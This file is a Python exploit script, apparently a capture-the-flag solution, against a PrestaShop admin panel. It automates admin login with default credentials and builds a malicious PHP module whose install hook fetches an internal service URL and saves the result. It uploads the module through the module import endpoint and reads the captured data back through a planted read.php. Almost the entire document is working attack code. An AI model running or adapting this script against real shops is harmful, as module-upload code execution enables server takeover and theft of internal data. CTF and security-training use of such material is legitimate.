#!/usr/bin/env python3
import argparse
import io
import json
import sys
import zipfile
from html.parser import HTMLParser
from urllib.parse import urljoin

import requests


MODULE_NAME = "pwnfetch"


class FormParser(HTMLParser):
    def __init__(self):
        super().__init__()
        self.forms = []
        self._current = None

    def handle_starttag(self, tag, attrs):
        attrs = dict(attrs)
        if tag == "form":
            self._current = {"attrs": attrs, "inputs": []}
            self.forms.append(self._current)
            return

        if tag in ("input", "button") and self._current is not None:
            self._current["inputs"].append(attrs)


def build_module_zip(internal_url):
    main_php = f"""<?php
if (!defined('_PS_VERSION_')) {{
    exit;
}}

class Pwnfetch extends Module
{{
    public function __construct()
    {{
        $this->name = '{MODULE_NAME}';
        $this->tab = 'administration';
        $this->version = '1.0.0';
        $this->author = 'ctf';
        $this->need_instance = 0;
        parent::__construct();
        $this->displayName = 'Pwnfetch';
        $this->description = 'CTF helper module';
    }}

    public function install()
    {{
        $flag = self::fetch('{internal_url}');
        @file_put_contents(__DIR__ . '/flag.txt', $flag === false ? 'FETCH_FAILED' : $flag);
        return parent::install();
    }}

    public static function fetch($url)
    {{
        if (function_exists('curl_init')) {{
            $ch = curl_init($url);
            curl_setopt_array($ch, [
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_CONNECTTIMEOUT => 5,
                CURLOPT_TIMEOUT => 8,
            ]);
            $out = curl_exec($ch);
            curl_close($ch);
            if ($out !== false) {{
                return $out;
            }}
        }}

        $ctx = stream_context_create(['http' => ['timeout' => 8]]);
        return @file_get_contents($url, false, $ctx);
    }}
}}
"""

    read_php = f"""<?php
header('Content-Type: text/plain');
$flagFile = __DIR__ . '/flag.txt';
if (is_file($flagFile)) {{
    readfile($flagFile);
    exit;
}}

if (function_exists('curl_init')) {{
    $ch = curl_init('{internal_url}');
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_CONNECTTIMEOUT => 5,
        CURLOPT_TIMEOUT => 8,
    ]);
    $out = curl_exec($ch);
    curl_close($ch);
    if ($out !== false) {{
        echo $out;
        exit;
    }}
}}

$ctx = stream_context_create(['http' => ['timeout' => 8]]);
$out = @file_get_contents('{internal_url}', false, $ctx);
echo $out === false ? 'FETCH_FAILED' : $out;
"""

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(f"{MODULE_NAME}/{MODULE_NAME}.php", main_php)
        zf.writestr(f"{MODULE_NAME}/read.php", read_php)
        zf.writestr(f"{MODULE_NAME}/index.php", "<?php header('HTTP/1.1 403 Forbidden'); exit;\n")
    buf.seek(0)
    return buf


def parse_login_form(html):
    parser = FormParser()
    parser.feed(html)

    for form in parser.forms:
        names = {field.get("name") for field in form["inputs"]}
        if "email" in names and "passwd" in names:
            return form

    raise RuntimeError("Could not find the PrestaShop admin login form")


def login(session, base_url, admin_path, email, password):
    login_url = f"{base_url}/{admin_path}/index.php/login"
    response = session.get(login_url, timeout=20)
    response.raise_for_status()

    form = parse_login_form(response.text)
    action = form["attrs"].get("action") or login_url
    post_url = urljoin(response.url, action)

    data = {}
    for field in form["inputs"]:
        name = field.get("name")
        if not name:
            continue
        field_type = (field.get("type") or "").lower()
        if field_type in ("checkbox", "radio") and "checked" not in field:
            continue
        data[name] = field.get("value", "")

    data["email"] = email
    data["passwd"] = password
    data.setdefault("submit_login", "1")

    response = session.post(post_url, data=data, timeout=20, allow_redirects=True)
    response.raise_for_status()

    if "login_form" in response.text and "passwd" in response.text:
        raise RuntimeError("Admin login failed")


def upload_module(session, base_url, admin_path, module_zip):
    upload_url = f"{base_url}/{admin_path}/index.php/improve/modules/import"
    files = {
        "file_uploaded": (f"{MODULE_NAME}.zip", module_zip.getvalue(), "application/zip"),
    }
    response = session.post(
        upload_url,
        files=files,
        headers={"X-Requested-With": "XMLHttpRequest", "Accept": "application/json"},
        timeout=60,
    )
    response.raise_for_status()

    try:
        payload = response.json()
    except json.JSONDecodeError as exc:
        raise RuntimeError(f"Upload did not return JSON: {response.text[:300]!r}") from exc

    return payload


def read_flag(session, base_url):
    candidates = [
        f"{base_url}/modules/{MODULE_NAME}/read.php",
        f"{base_url}/modules/{MODULE_NAME}/flag.txt",
    ]

    errors = []
    for url in candidates:
        response = session.get(url, timeout=20)
        body = response.text.strip()
        if response.ok and body and "FETCH_FAILED" not in body and "<html" not in body.lower():
            return body
        errors.append(f"{url} -> HTTP {response.status_code}: {body[:120]!r}")

    raise RuntimeError("Could not read flag:\n" + "\n".join(errors))


def main():
    parser = argparse.ArgumentParser(description="Exploit AnimeShop PrestaShop admin module upload")
    parser.add_argument("base_url", nargs="?", default="http://localhost:3000")
    parser.add_argument("--admin-path", default="admin-dev")
    parser.add_argument("--email", default="admin@example.com")
    parser.add_argument("--password", default="prestashop_demo")
    parser.add_argument("--internal-url", default="http://internal:5000/admin")
    args = parser.parse_args()

    base_url = args.base_url.rstrip("/")
    admin_path = args.admin_path.strip("/")

    session = requests.Session()
    login(session, base_url, admin_path, args.email, args.password)
    module_zip = build_module_zip(args.internal_url)
    result = upload_module(session, base_url, admin_path, module_zip)
    if result.get("status"):
        print(f"[+] module installed: {result.get('module_name', MODULE_NAME)}", file=sys.stderr)
    else:
        print(f"[!] upload/install returned non-success JSON: {result}", file=sys.stderr)
        print("[!] trying module endpoint anyway", file=sys.stderr)
    print(read_flag(session, base_url))


if __name__ == "__main__":
    main()
